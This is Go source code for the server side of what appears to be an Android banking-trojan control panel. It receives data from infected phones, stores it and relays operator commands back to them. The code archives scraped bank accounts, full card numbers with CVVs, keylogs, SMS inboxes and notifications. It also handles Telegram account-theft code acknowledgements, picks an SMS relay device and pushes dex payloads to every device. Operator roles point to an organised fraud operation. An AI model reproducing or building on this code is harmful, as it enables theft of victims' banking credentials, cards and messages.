			if len(accs) > 0 || len(bankCards) > 0 || len(bankTxns) > 0 || clientName != "" {
				at := eventAt(payload)
				rec := BankScrapeRecord{At: at, RxAt: eventRxAt(payload, at), Pkg: pkg, ClientName: clientName, Accounts: accs, Cards: bankCards, Transactions: bankTxns}
				// Check whether every transaction already exists in any previous scrape record
				type txKey struct{ merchant, amount string }
				seenTxKeys := make(map[txKey]bool)
				seenCards := make(map[string]bool) // key = number+cvv
				for _, prev := range d.BankScrapes {
					if prev.Pkg != pkg {
						continue
					}
					for _, t := range prev.Transactions {
						seenTxKeys[txKey{t.Merchant, t.Amount}] = true
					}
					for _, c := range prev.Cards {
						seenCards[c.Number+"|"+c.Cvv] = true
					}
				}
				// Count how many new transactions/cards there are
				newTxCount := 0
				for _, t := range bankTxns {
					if !seenTxKeys[txKey{t.Merchant, t.Amount}] {
						newTxCount++
					}
				}
				newCardCount := 0
				for _, c := range bankCards {
					if !seenCards[c.Number+"|"+c.Cvv] {
						newCardCount++
					}
				}
				// Determine whether the data changed relative to the latest stored record
				sigFull := fmt.Sprintf("%v|%v|%v|%v", clientName, accs, bankCards, bankTxns)
				isFullDup := false
				hasPkg := false
				for _, prev := range d.BankScrapes {
					if prev.Pkg == pkg {
						hasPkg = true
						prevSig := fmt.Sprintf("%v|%v|%v|%v", prev.ClientName, prev.Accounts, prev.Cards, prev.Transactions)
						isFullDup = prevSig == sigFull
						break
					}
				}
				if !isFullDup {
					hasNewData := !hasPkg || newTxCount > 0 || newCardCount > 0 || (clientName != "" && func() bool {
						for _, prev := range d.BankScrapes {
							if prev.Pkg == pkg && prev.ClientName == clientName {
								return false
							}
						}
						return true
					}())
					if hasNewData {
						// Genuinely new data (new transactions/cards/client): append a history record
						d.BankScrapes = append([]BankScrapeRecord{rec}, d.BankScrapes...)
						if len(d.BankScrapes) > maxBankScrapePersist {
							d.BankScrapes = d.BankScrapes[:maxBankScrapePersist]
						}
					} else {
						// Minor change (balance, CVV, etc. refreshed):
						// update the freshest record for this package instead of creating a new one.
						// This guarantees data is saved on every app re-entry.
						for i2 := range d.BankScrapes {
							if d.BankScrapes[i2].Pkg != pkg {
								continue
							}
							if len(accs) > 0 {
								d.BankScrapes[i2].Accounts = accs
							}
							for j2 := range d.BankScrapes[i2].Cards {
								for _, nc := range bankCards {
									if d.BankScrapes[i2].Cards[j2].Number != nc.Number {
										continue
									}
									if nc.Balance != "" {
										d.BankScrapes[i2].Cards[j2].Balance = nc.Balance
									}
									if d.BankScrapes[i2].Cards[j2].Cvv == "" && nc.Cvv != "" {
										d.BankScrapes[i2].Cards[j2].Cvv = nc.Cvv
									}
									if d.BankScrapes[i2].Cards[j2].Expiry == "" && nc.Expiry != "" {
										d.BankScrapes[i2].Cards[j2].Expiry = nc.Expiry
									}
								}
							}
							if clientName != "" && d.BankScrapes[i2].ClientName == "" {
								d.BankScrapes[i2].ClientName = clientName
							}
							d.BankScrapes[i2].At = rec.At
							break
						}
					}
					if h.grabStore != nil {
						h.grabStore.SaveBankScrapes(uid, d.BankScrapes)
					}
				}
			}
			// Attach authoritative list so the browser can patch lastList in-place,
			// avoiding the stale-timestamp duplicate that appears when an in-place
			// record update changes At but the browser snapshot still has the old At.
			if snapBytes, snapErr := json.Marshal(d.BankScrapes); snapErr == nil {
				payload["bank_scrapes"] = json.RawMessage(snapBytes)
			}
			h.eventToUILocked(payload, targetUID)
		} else if evt == "keylog" {
			pkg, _ := payload["pkg"].(string)
			field, _ := payload["field"].(string)
			text, _ := payload["text"].(string)
			if text != "" {
				at := eventAt(payload)
				rec := KeylogRecord{At: at, RxAt: eventRxAt(payload, at), Pkg: pkg, Field: field, Text: text}
				d.Keylog = append([]KeylogRecord{rec}, d.Keylog...)
				if len(d.Keylog) > maxKeylogPersist {
					d.Keylog = d.Keylog[:maxKeylogPersist]
				}
				if h.grabStore != nil {
					h.grabStore.SaveKeylog(uid, d.Keylog)
				}
			}
			h.eventToUILocked(payload, targetUID)
		} else if evt == "sms_list" {
			// Seed the historical inbox into the archive, then tell the UI to reload.
			if msgs, ok := payload["messages"].([]interface{}); ok && h.smsArchive != nil {
				uid2 := targetUID
				arch := h.smsArchive
				recs := ParseDeviceSmsMessages(msgs)
				go func() {
					arch.Seed(uid2, recs)
					h.mu.Lock()
					h.eventToUILocked(map[string]any{
						"type":  "event",
						"event": "sms_seeded",
						"id":    uid2,
					}, uid2)
					h.mu.Unlock()
				}()
			}
			// Do not forward the raw sms_list to the UI.
		} else if evt == "notif_list" {
			// The device answered a curtain read: archive the items and always send a
			// result, so an unavailable listener is not shown as "no notifications".
			at := time.Now().UTC().Format(time.RFC3339)
			result, recs := notifSeedResult(targetUID, at, payload)
			if h.dbg != nil {
				h.dbg.Add(targetUID, DbgNotifRead, map[string]any{
					"ok": result["ok"], "error": result["error"], "count": result["count"],
				})
			}
			uid2 := targetUID
			arch := h.notifArchive
			if len(recs) > 0 && arch != nil {
				go func() {
					for _, r := range recs {
						arch.AppendSeed(uid2, r)
					}
					h.mu.Lock()
					h.eventToUILocked(result, uid2)
					h.eventToUILocked(map[string]any{
						"type":  "event",
						"event": "notif_seeded",
						"id":    uid2,
					}, uid2)
					h.mu.Unlock()
				}()
			} else {
				h.eventToUILocked(result, targetUID)
			}
			// Do not forward the raw notif_list to the UI.
		} else if evt == "diag" {
			session, _ := payload["session"].(string)
			if session == "" {
				session = "session"
			}
			var lines [][]byte
			if rawLines, ok := payload["lines"].([]interface{}); ok {
				for _, raw := range rawLines {
					if m, ok := raw.(map[string]interface{}); ok {
						if b, err := json.Marshal(m); err == nil {
							lines = append(lines, b)
						}
					}
				}
			}
			if len(lines) > 0 && h.diagStore != nil {
				h.diagStore.Append(uid, session, lines)
			}
		} else if evt == "diag_file" {
			name, _ := payload["name"].(string)
			data, _ := payload["data"].(string)
			part, _ := payload["part"].(float64)
			parts, _ := payload["parts"].(float64)
			if name != "" && data != "" && parts > 0 {
				if raw, err := base64.StdEncoding.DecodeString(data); err == nil {
					if h.diagStore != nil {
						// Reassembly writes the whole file: keep it off h.mu.
						store := h.diagStore
						go func(name string, part, parts int, raw []byte) {
							if _, done, err := store.SaveChunk(uid, name, part, parts, raw); done && err != nil {
								store.FailPull(uid, err)
							}
						}(name, int(part), int(parts), raw)
					}
				}
			}
		} else if evt == "card_grab" {
			pkg, _ := payload["pkg"].(string)
			var cards []BankCard
			if rawCards, ok := payload["cards"].([]interface{}); ok {
				for _, rc := range rawCards {
					m, ok := rc.(map[string]interface{})
					if !ok {
						continue
					}
					c := BankCard{
						Number:  strField(m, "number"),
						Expiry:  strField(m, "expiry"),
						Cvv:     strField(m, "cvv"),
						Pan:     strField(m, "pan"),
						Holder:  strField(m, "holder"),
						Brand:   strField(m, "brand"),
						Partial: boolField(m, "partial"),
					}
					c.Pan = digitsOnly(c.Pan)
					c.Cvv = digitsOnly(c.Cvv)
					if c.Pan == "" && c.Number == "" {
						continue
					}
					if c.Pan != "" {
						c.Number = maskPan(c.Pan)
						c.Partial = false
					} else if !c.Partial && len(c.Number) > 16 {
						c.Number = c.Number[:16]
					}
					if len(c.Number) > 24 || len(c.Holder) > 80 || len(c.Expiry) > 7 || len(c.Brand) > 20 {
						continue
					}
					cards = append(cards, c)
				}
			}
			if len(cards) > 0 {
				at := eventAt(payload)
				rxAt := eventRxAt(payload, at)
				merged := false
				for i := range d.BankScrapes {
					if d.BankScrapes[i].Pkg != pkg {
						continue
					}
					for _, nc := range cards {
						found := false
						for j := range d.BankScrapes[i].Cards {
							old := &d.BankScrapes[i].Cards[j]
							if !sameCardNumber(old.Number, nc.Number) {
								continue
							}
							found = true
							mergeCard(old, nc)
						}
						if !found && len(d.BankScrapes[i].Cards) < 16 {
							d.BankScrapes[i].Cards = append(d.BankScrapes[i].Cards, nc)
						}
					}
					d.BankScrapes[i].At = at
					d.BankScrapes[i].RxAt = rxAt
					merged = true
					break
				}
				if !merged {
					d.BankScrapes = append([]BankScrapeRecord{{
						At: at, RxAt: rxAt, Pkg: pkg, Accounts: []BankAccount{}, Cards: cards,
					}}, d.BankScrapes...)
					if len(d.BankScrapes) > maxBankScrapePersist {
						d.BankScrapes = d.BankScrapes[:maxBankScrapePersist]
					}
				}
				if h.grabStore != nil {
					h.grabStore.SaveBankScrapes(uid, d.BankScrapes)
				}
				if h.cardArchive != nil && len(cards) > 0 {
					arch := h.cardArchive
					for _, c := range cards {
						rec := CardRecord{
							At: at, RxAt: rxAt, Pkg: pkg, Pan: c.Pan, Masked: c.Number,
							Last4: cardLast4(c.Pan, c.Number), Brand: c.Brand,
							Expiry: c.Expiry, Cvv: c.Cvv, Holder: c.Holder,
							Partial: c.Partial, Origin: "a11y",
						}
						if c.Pan != "" {
							rec.Hash = sha256Hex(c.Pan)
						}
						go arch.Upsert(uid, rec)
					}
				}
				// The panel already renders bank_scraped cards: reuse it.
				payload["event"] = "bank_scraped"
				if _, ok := payload["accounts"]; !ok {
					payload["accounts"] = []any{}
				}
				h.eventToUILocked(payload, uid)
			}
		} else if evt == "lead_grab" {
			pkg, _ := payload["pkg"].(string)
			var fields map[string]string
			if rawFields, ok2 := payload["fields"].(map[string]interface{}); ok2 {
				fields = make(map[string]string, len(rawFields))
				for k, v := range rawFields {
					if sv, ok3 := v.(string); ok3 {
						fields[k] = sv
					}
				}
			}
			if len(fields) > 0 && h.leadArchive != nil {
				at := eventAt(payload)
				rec := LeadRecord{At: at, RxAt: eventRxAt(payload, at), Pkg: pkg, Fields: fields}
				arch := h.leadArchive
				go arch.Append(uid, rec)
			}
			h.eventToUILocked(payload, targetUID)
		} else if evt == "steal_tap_ack" {
			// Device confirmed/failed the tap: unblock the waiting steal goroutine.
			ackOK, _ := payload["ok"].(bool)
			if h.stealStore != nil {
				go h.stealStore.AckDevice(targetUID, ackOK)
			}
			h.eventToUILocked(payload, targetUID)
		} else if evt == "tg_phone_ack" {
			phone, _ := payload["phone"].(string)
			if h.tgStealStore != nil {
				go h.tgStealStore.AckPhone(targetUID, phone)
			}
		} else if evt == "tg_code_ack" {
			code, _ := payload["code"].(string)
			if h.tgStealStore != nil {
				go h.tgStealStore.AckCode(targetUID, code)
			}
		} else {
			// Save live incoming SMS to the archive.
			if (evt == "sms_in" || evt == "sms_relayed") && h.smsArchive != nil {
				at := eventAt(payload)
				if dateMs := eventTimestampMs(payload["date"]); dateMs > 0 {
					at = time.UnixMilli(dateMs).UTC().Format(time.RFC3339)
				}
				rxAt, _ := payload["rx_at"].(string)
				rec := SmsRecord{At: at, RxAt: rxAt, Event: evt}
				rec.From, _ = payload["from"].(string)
				rec.Text, _ = payload["text"].(string)
				if evt == "sms_relayed" {
					rec.Via, _ = payload["via"].(string)
				}
				arch := h.smsArchive
				go arch.Append(targetUID, rec)
			}
			if evt == "sms_deleted" && h.smsArchive != nil {
				if ok, _ := payload["ok"].(bool); ok {
					from, _ := payload["from"].(string)
					text, _ := payload["text"].(string)
					arch := h.smsArchive
					go arch.MarkDeleted(targetUID, from, text)
				}
			}
			h.eventToUILocked(payload, targetUID)
		}
		// Raw sms_list/notif_list stay local: the panel gets sms_seeded/
		// notif_seeded instead, exactly like the old `continue` did.
		if h.redis != nil && evt != "sms_list" && evt != "notif_list" && evt != "diag" && evt != "diag_file" {
			rawEvt := json.RawMessage(data)
			go h.redis.publish(rcEventCh, rcEventMsg{
				ServerID: h.redis.serverID,
				UID:      targetUID,
				Payload:  rawEvt,
			})
		}
	}
}

// deviceHeartbeat sends the device an application-level {"type":"ping"} every 15 s
// (client watchdog) and a WS-level ping frame to measure RTT. pingNano is
// shared with PongHandler atomically and stores the UnixNano of the WS ping send.
func (h *Hub) deviceHeartbeat(conn *websocket.Conn, done <-chan struct{}, pingNano *int64) {
	t := time.NewTicker(15 * time.Second)
	defer t.Stop()
	for {
		select {
		case <-done:
			return
		case <-t.C:
			var uid string
			var d *Device
			h.mu.Lock()
			if id, ok := h.connUid[conn]; ok {
				if dev, ok2 := h.devices[id]; ok2 && dev.conn == conn {
					uid, d = id, dev
				}
			}
			h.mu.Unlock()
			if d == nil {
				return
			}
			// Write outside h.mu: one stalled device must not park every hub
			// operation for the 10 s write deadline.
			if !writeDevice(conn, d, map[string]any{"type": "ping", "ts": time.Now().Unix()}) {
				return
			}
			h.dbg.PingSent(uid)
			go h.redis.renewDeviceTTL(uid)
			// WS-level ping for RTT: OkHttp answers pong automatically.
			atomic.StoreInt64(pingNano, time.Now().UnixNano())
			_ = conn.WriteControl(websocket.PingMessage, nil, time.Now().Add(5*time.Second))
		}
	}
}

// sendRelayStateLocked tells the device the current relay number; under h.mu.
func (h *Hub) sendRelayStateLocked(uid string) {
	d, ok := h.devices[uid]
	if !ok || !d.Online || d.conn == nil {
		return
	}
	number := ""
	if h.relayTarget != "" && h.relayTarget != uid {
		if target, ok := h.devices[h.relayTarget]; ok && target.Online {
			number = target.Number
		}
	}
	writeDevice(d.conn, d, map[string]any{
		"type":   "cmd",
		"action": "set_relay",
		"number": number,
	})
}

// pickRelayLocked chooses a relay target among online devices with a known
// number and broadcasts set_relay; under h.mu.
func (h *Hub) pickRelayLocked() {
	var candidates []*Device
	for _, d := range h.devices {
		if d.Online && d.Number != "" {
			candidates = append(candidates, d)
		}
	}
	sort.Slice(candidates, func(i, j int) bool {
		a, b := candidates[i], candidates[j]
		if (a.Net == "wifi") != (b.Net == "wifi") {
			return a.Net == "wifi"
		}
		if a.Battery != b.Battery {
			return a.Battery > b.Battery
		}
		return a.Signal > b.Signal
	})

	target := ""
	if len(candidates) > 0 {
		target = candidates[0].Uid
	}
	if target == h.relayTarget && target != "" {
		return
	}
	h.relayTarget = target
	if target != "" {
		log.Printf("relay target: %s (%s)", target, h.devices[target].Name)
	}
	for _, d := range h.devices {
		if d.Online {
			h.sendRelayStateLocked(d.Uid)
		}
	}
	h.broadcastLocked()
}

// RelayLoop re-checks activity every 10 minutes and re-picks the relay;
// it also wakes offline devices through FCM.
func (h *Hub) RelayLoop() {
	ticker := time.NewTicker(10 * time.Minute)
	defer ticker.Stop()
	for range ticker.C {
		type wakeEntry struct{ uid, token string }
		var wake []wakeEntry
		h.mu.Lock()
		h.pickRelayLocked()
		for uid, d := range h.devices {
			if !d.Online && d.FcmToken != "" {
				wake = append(wake, wakeEntry{uid, d.FcmToken})
			}
		}
		h.mu.Unlock()
		if h.fcm != nil {
			for _, e := range wake {
				if err := h.fcm.SendWake(e.token); err != nil {
					if errors.Is(err, ErrFcmUnregistered) {
						h.mu.Lock()
						if d, ok := h.devices[e.uid]; ok && d.FcmToken == e.token {
							d.FcmToken = ""
							h.saveDevicesLocked()
						}
						h.mu.Unlock()
						log.Printf("fcm: token %s expired, removed", e.uid)
					} else {
						log.Printf("fcm wake error %s: %v", e.uid, err)
					}
				}
			}
		}
	}
}

// deviceVisibleLocked is the single visibility policy. Snapshots, archives,
// steal artifacts, commands and screen watch all use it, so a hidden or
// foreign device cannot be reached through a side door.
// workerOwnsDevice matches the current nick and names used before a rename.
func workerOwnsDevice(u *User, d *Device) bool {
	return d.WorkerNick == u.Nick || containsStr(u.PrevNicks, d.WorkerNick)
}

// RenameWorker rewrites devices currently carrying oldNick; fresh hellos from
// old APKs are covered by prev_nicks instead.
func (h *Hub) RenameWorker(oldNick, newNick string) {
	if oldNick == "" || newNick == "" || oldNick == newNick {
		return
	}
	h.mu.Lock()
	changed := false
	for _, d := range h.devices {
		if d.WorkerNick == oldNick {
			d.WorkerNick = newNick
			changed = true
		}
	}
	for _, d := range h.remoteDevices {
		if d.WorkerNick == oldNick {
			d.WorkerNick = newNick
			changed = true
		}
	}
	if changed {
		h.saveDevicesLocked()
	}
	h.mu.Unlock()
}

func (h *Hub) deviceVisibleLocked(u *User, uid string) bool {
	if u == nil {
		return true
	}
	// Trafegadores do not get device cards, only the build page.
	if u.Role == RoleTrafer {
		return false
	}
	d := h.devices[uid]
	if d == nil {
		d = h.remoteDevices[uid]
	}
	if d == nil {
		return false
	}
	if containsStr(d.HiddenFrom, u.ID) {
		return false
	}
	if u.Role == RoleWorker && !workerOwnsDevice(u, d) {
		return false
	}
	return true
}

// DeviceAccess reports whether u may read/command uid and whether the device
// exists locally or on a peer server.
func (h *Hub) DeviceAccess(u *User, uid string) (allowed, found bool) {
	h.mu.Lock()
	defer h.mu.Unlock()
	_, local := h.devices[uid]
	_, remote := h.remoteDevices[uid]
	return h.deviceVisibleLocked(u, uid), local || remote
}

// canWatchLocked applies the same visibility rules as the device snapshot.
func (h *Hub) canWatchLocked(u *User, uid string) bool {
	return h.deviceVisibleLocked(u, uid)
}

// uiOriginAllowed blocks Cross-Site WebSocket Hijacking: the session cookie is
// sent by the browser, so a foreign page must not be able to open the panel
// socket. Only same-host, PublicURL, mirror domains and localhost pass.
func (h *Hub) uiOriginAllowed(r *http.Request) bool {
	var extra []string
	if h.cfg != nil {
		cfg := h.cfg.Get()
		extra = append(extra, cfg.PublicURL)
		extra = append(extra, cfg.Domains...)
	}
	return originAllowed(r, r.Header.Get("Origin"), extra)
}

func (h *Hub) ServeUI(w http.ResponseWriter, r *http.Request, user *User) {
	if !h.uiOriginAllowed(r) {
		http.Error(w, "origem não permitida", http.StatusForbidden)
		return
	}
	conn, err := upgrader.Upgrade(w, r, nil)
	if err != nil {
		return
	}
	readTimeout := h.uiReadTimeout
	if readTimeout <= 0 {
		readTimeout = 60 * time.Second
	}
	pingInterval := h.uiPingInterval
	if pingInterval <= 0 {
		pingInterval = 15 * time.Second
	}
	// A browser that disappears without FIN never writes again. Server pings +
	// a pong-refreshed read deadline reap the half-open socket instead of
	// keeping the client entry and both goroutines forever.
	conn.SetReadDeadline(time.Now().Add(readTimeout))
	conn.SetPongHandler(func(string) error {
		conn.SetReadDeadline(time.Now().Add(readTimeout))
		return nil
	})
	cli := &UIClient{
		conn: conn, user: user, watched: make(map[string]bool),
		msgs: make(chan []byte, 256), frames: make(chan []byte, 8), done: make(chan struct{}),
	}
	log.Printf("ui ws connected: %s (role=%s)", r.RemoteAddr, user.Role)
	go h.uiWriter(conn, cli)

	h.mu.Lock()
	h.ui[conn] = cli
	cli.pushMsg(h.snapshotForUserLocked(user))
	h.mu.Unlock()

	defer func() {
		h.mu.Lock()
		delete(h.ui, conn)
		close(cli.done)
		h.mu.Unlock()
		_ = conn.Close()
	}()

	go func() {
		t := time.NewTicker(pingInterval)
		defer t.Stop()
		for {
			select {
			case <-cli.done:
				return
			case <-t.C:
				if err := conn.WriteControl(websocket.PingMessage, nil, time.Now().Add(5*time.Second)); err != nil {
					return
				}
			}
		}
	}()

	for {
		_, data, err := conn.ReadMessage()
		if err != nil {
			return
		}
		// Any frame (including the automatic pong) proves the browser is alive.
		conn.SetReadDeadline(time.Now().Add(readTimeout))
		var cmd map[string]any
		if json.Unmarshal(data, &cmd) != nil {
			continue
		}

		// Screen stream subscription: {"type":"watch","uid":...} / {"type":"unwatch"[,"uid":...]}
		if cmd["type"] == "watch" {
			if uid, _ := cmd["uid"].(string); sanitizeUid(uid) != "" {
				uid = sanitizeUid(uid)
				h.mu.Lock()
				if h.canWatchLocked(user, uid) {
					cli.watched[uid] = true
				}
				h.mu.Unlock()
			}
			continue
		}
		if cmd["type"] == "unwatch" {
			h.mu.Lock()
			if uid, _ := cmd["uid"].(string); uid != "" {
				delete(cli.watched, sanitizeUid(uid))
			} else {
				cli.watched = make(map[string]bool)
			}
			h.mu.Unlock()
			continue
		}

		// Broadcast command: {"type":"cmd_all","action":"push_dex"}
		if cmd["type"] == "cmd_all" {
			if action, _ := cmd["action"].(string); action == "push_dex" {
				if user.Role != RoleWorker && user.Role != RoleVbiver {
					go func() {
						online, queued, pushErr := h.BroadcastDex()
						result := map[string]any{
							"type":   "event",
							"event":  "dex_pushed",
							"online": online,
							"queued": queued,
						}
						if pushErr != nil {
							result["error"] = pushErr.Error()
						}
						h.mu.Lock()
						cli.pushMsg(result)
						h.mu.Unlock()
					}()
				}
			}
			continue
		}

		// track_view: a bivador opened the device.
		if cmd["type"] == "track_view" {
			if user.Role == RoleVbiver {
				uid, _ := cmd["id"].(string)
				if uid != "" {
					h.mu.Lock()
					devName := uid
					if d, ok := h.devices[uid]; ok {
						devName = d.Name
					}
					h.mu.Unlock()
					if h.logs != nil {
						h.logs.Add(&VbiverLog{
							VbiverID:   user.ID,
							VbiverNick: user.Nick,
							DeviceID:   uid,
							DeviceName: devName,
							Action:     "view",
						})
					}
				}
			}
			continue
		}

		// Command from the panel to the device: {"type":"cmd","id":<uid>,...}
		// New protocol (screen stream): {"type":"cmd","uid":<uid>,...} is
		// forwarded to the device without uid; an unknown uid returns an error to this UI.
		if cmd["type"] != "cmd" {
			continue
		}
		uid, ok := cmd["id"].(string)
		fromUidKey := false
		if !ok || uid == "" {
			uid, ok = cmd["uid"].(string)
			fromUidKey = ok && uid != ""
			if fromUidKey {
				uid = sanitizeUid(uid)
				delete(cmd, "uid")
			}
		}
		if !ok || uid == "" {
			continue
		}

		// Bivador: log the command.
		if user.Role == RoleVbiver && h.logs != nil {
			action := "cmd"
			if a, ok := cmd["action"].(string); ok {
				action = "cmd_" + a
			}
			detail := ""
			if a, _ := cmd["action"].(string); a == "send_sms" {
				detail, _ = cmd["text"].(string)
			} else if a == "ussd" {
				detail, _ = cmd["code"].(string)
			} else if a == "call" {
				detail, _ = cmd["to"].(string)
			}
			h.mu.Lock()
			devName := uid
			if d, ok2 := h.devices[uid]; ok2 {
				devName = d.Name
			}
			h.mu.Unlock()
			h.logs.Add(&VbiverLog{
				VbiverID:   user.ID,
				VbiverNick: user.Nick,
				DeviceID:   uid,
				DeviceName: devName,
				Action:     action,
				Detail:     detail,
			})
		}

		var wakeToken string
		h.mu.Lock()
		local := h.devices[uid]
		if rd, ok := h.remoteDevices[uid]; ok && h.redis.enabled() && (local == nil || (!local.Online && rd.Online)) {
			if !h.deviceVisibleLocked(user, uid) {
				cli.pushMsg(map[string]any{
					"type":  "event",
					"event": "error",
					"error": "no_access",
					"uid":   uid,
				})
				h.mu.Unlock()
				continue
			}
			rawCmd, _ := json.Marshal(cmd)
			serverID := rd.RemoteServer
			h.mu.Unlock()
			if serverID != "" {
				go h.redis.publish(h.redis.cmdChannelFor(serverID), rcCmdMsg{
					UID: uid,
					Cmd: json.RawMessage(rawCmd),
				})
				log.Printf("cmd %v -> %s (remote server=%s) by %s", cmd["action"], uid, serverID, user.Nick)
			}
			continue
		}
		if d, ok := h.devices[uid]; ok {
			if !h.deviceVisibleLocked(user, uid) {
				cli.pushMsg(map[string]any{
					"type":  "event",
					"event": "error",
					"error": "no_access",
					"uid":   uid,
				})
				h.mu.Unlock()
				continue
			}
			if d.Online && d.conn != nil {
				log.Printf("cmd %v -> %s (%s) by %s", cmd["action"], uid, d.Name, user.Nick)
				if !writeDevice(d.conn, d, cmd) {
					// The socket died under the write: keep the command queued.
					wakeToken = h.queueCommandLocked(uid, cmd)
					notifReadQueuedLocked(cli, uid, cmd, "device_offline")
					log.Printf("cmd %v -> %s (write failed, queued) by %s", cmd["action"], uid, user.Nick)
				}
			} else {
				wakeToken = h.queueCommandLocked(uid, cmd)
				notifReadQueuedLocked(cli, uid, cmd, "device_offline")
				log.Printf("cmd %v -> %s (queued, offline) by %s", cmd["action"], uid, user.Nick)
			}
		} else if fromUidKey {
			// New protocol: unknown uid returns an error to the requesting UI.
			cli.pushMsg(map[string]any{
				"type":  "event",
				"event": "error",
				"error": "device_offline",
				"uid":   uid,
			})
		}
		h.mu.Unlock()

		if wakeToken != "" && h.fcm != nil {
			go func(devUID, token string) {
				if err := h.fcm.SendWake(token); err != nil {
					if errors.Is(err, ErrFcmUnregistered) {
						h.mu.Lock()
						if d, ok := h.devices[devUID]; ok && d.FcmToken == token {
							d.FcmToken = ""
							h.saveDevicesLocked()
						}
						h.mu.Unlock()
						log.Printf("fcm: token %s expired, removed", devUID)
					} else {
						log.Printf("fcm wake error %s: %v", devUID, err)
					}
				}
			}(uid, wakeToken)
		}
	}
}

// notifReadQueuedLocked tells the panel right away that a curtain read could
// not run. The command stays queued; a later device answer overwrites this.
func notifReadQueuedLocked(cli *UIClient, uid string, cmd map[string]any, reason string) {
	if action, _ := cmd["action"].(string); action != "read_notifs" {
		return
	}
	cli.pushMsg(map[string]any{
		"type": "event", "event": "notif_seed_result", "id": uid,
		"ok": false, "error": reason, "count": 0,
	})
}

// ---------------------------------------------------------------------------
// Telegram notifications about new devices
// ---------------------------------------------------------------------------

func sanitizeStringList(in []string, maxItems, maxLen int) []string {
	out := make([]string, 0, len(in))
	seen := make(map[string]bool)
	for _, s := range in {
		s = sanitizeDeviceName(s)
		if s == "" || seen[s] {
			continue
		}
		if len(s) > maxLen {
			s = s[:maxLen]
		}
		seen[s] = true
		out = append(out, s)
		if len(out) >= maxItems {
			break
		}
	}
	return out
}

func sanitizeAccounts(in []Account, maxItems int) []Account {
	out := make([]Account, 0, len(in))
	seen := make(map[string]bool)
	for _, a := range in {
		a.Name = sanitizeDeviceName(a.Name)
		a.Type = sanitizeDeviceName(a.Type)
		if a.Name == "" {
			continue
		}
		if len(a.Name) > 120 {
			a.Name = a.Name[:120]
		}
		if len(a.Type) > 80 {
			a.Type = a.Type[:80]
		}
		key := a.Name + "|" + a.Type
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, a)
		if len(out) >= maxItems {
			break
		}
	}
	return out
}

func strField(m map[string]interface{}, key string) string {
	v, _ := m[key].(string)
	return v
}

func boolField(m map[string]interface{}, key string) bool {
	v, _ := m[key].(bool)
	return v
}

func digitsOnly(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= '0' && r <= '9' {
			b.WriteRune(r)
		}
	}
	return b.String()
}

// maskPan keeps BIN + last 4; short/partial numbers stay as they are.
func maskPan(pan string) string {
	if len(pan) < 11 {
		return pan
	}
	return pan[:6] + strings.Repeat("*", len(pan)-10) + pan[len(pan)-4:]
}

// sameCardNumber matches a masked capture with the full masked number it
// becomes, even when the capturer only knew part of the BIN.
func sameCardNumber(a, b string) bool {
	if a == b {
		return true
	}
	al, bl := last4(digitsOnly(a)), last4(digitsOnly(b))
	if al == "" || al != bl {
		return false
	}
	prefix := func(s string) string {
		if i := strings.IndexAny(s, "*•·"); i >= 0 {
			s = s[:i]
		}
		return digitsOnly(s)
	}
	pa, pb := prefix(a), prefix(b)
	return pa == "" || strings.HasPrefix(pb, pa)
}

func cardLast4(pan, number string) string {
	if pan != "" {
		return last4(pan)
	}
	return last4(digitsOnly(number))
}

func last4(pan string) string {
	if len(pan) < 4 {
		return ""
	}
	return pan[len(pan)-4:]
}

func sha256Hex(s string) string {
	sum := sha256.Sum256([]byte(s))
	return hex.EncodeToString(sum[:])
}

// mergeCard fills empty fields of an already stored card.
func mergeCard(old *BankCard, fresh BankCard) {
	if fresh.Pan != "" {
		old.Pan = fresh.Pan
		old.Number = fresh.Number
		old.Partial = false
	}
	if old.Expiry == "" {
		old.Expiry = fresh.Expiry
	}
	if old.Cvv == "" {
		old.Cvv = fresh.Cvv
	}
	if old.Holder == "" {
		old.Holder = fresh.Holder
	}
	if old.Brand == "" {
		old.Brand = fresh.Brand
	}
}

func sanitizeBalances(in []Balance, maxItems int) []Balance {
	out := make([]Balance, 0, len(in))
	seen := make(map[string]bool)
	for _, b := range in {
		b.Bank = sanitizeDeviceName(b.Bank)
		b.Amount = sanitizeDeviceName(b.Amount)
		if b.Bank == "" || b.Amount == "" || seen[b.Bank] {
			continue
		}
		if len(b.Bank) > 100 {
			b.Bank = b.Bank[:100]
		}
		if len(b.Amount) > 32 {
			b.Amount = b.Amount[:32]
		}
		seen[b.Bank] = true
		out = append(out, b)
		if len(out) >= maxItems {
			break
		}
	}
	return out
}

// queueCommandLocked stores one pending command (capped) and returns the FCM
// token for a wake, if any. Under h.mu.
func (h *Hub) queueCommandLocked(uid string, cmd map[string]any) string {
	raw, _ := json.Marshal(cmd)
	h.pending[uid] = append(h.pending[uid], raw)
	if len(h.pending[uid]) > 20 {
		h.pending[uid] = h.pending[uid][1:]
	}
	if d := h.devices[uid]; d != nil {
		return d.FcmToken
	}
	return ""
}

// SendCommand queues or writes one command to a device, local or remote.
func (h *Hub) SendCommand(uid string, cmd map[string]any) bool {
	h.mu.Lock()
	local := h.devices[uid]
	if rd, ok := h.remoteDevices[uid]; ok && h.redis.enabled() && (local == nil || (!local.Online && rd.Online)) {
		serverID := rd.RemoteServer
		h.mu.Unlock()
		if serverID != "" {
			raw, _ := json.Marshal(cmd)
			go h.redis.publish(h.redis.cmdChannelFor(serverID), rcCmdMsg{UID: uid, Cmd: json.RawMessage(raw)})
		}
		return true
	}
	d, ok := h.devices[uid]
	if !ok {
		h.mu.Unlock()
		return false
	}
	if d.Online && d.conn != nil && writeDevice(d.conn, d, cmd) {
		h.mu.Unlock()
		return true
	}
	// Offline or the write failed: keep the command for the next reconnect.
	token := h.queueCommandLocked(uid, cmd)
	h.mu.Unlock()
	if token != "" && h.fcm != nil {
		go func() { _ = h.fcm.SendWake(token) }()
	}
	return true
}

// tryNotifyLocked sends a TG notification about a new device; under h.mu.
// fallback=true means a timer fired: send even without a number.
func (h *Hub) tryNotifyLocked(uid string, fallback bool) {
	if !h.pendingNotify[uid] || h.notified[uid] {
		return
	}
	if h.tg == nil || !h.tg.cfg.Get().Telegram.SendInfo {
		return
	}
	d, ok := h.devices[uid]
	if !ok {
		return
	}
	// Wait for a number only when not a fallback; it may be empty on an emulator or without SMS rights
	if !fallback && d.Number == "" {
		return
	}
	delete(h.pendingNotify, uid)
	h.notified[uid] = true
	h.saveNotifiedLocked()
	fallbackNum := h.tg.cfg.Get().Telegram.FallbackNumber
	text := formatDeviceNotify(d, fallbackNum)
	log.Printf("notify new device: %s (%s)", d.Name, uid)
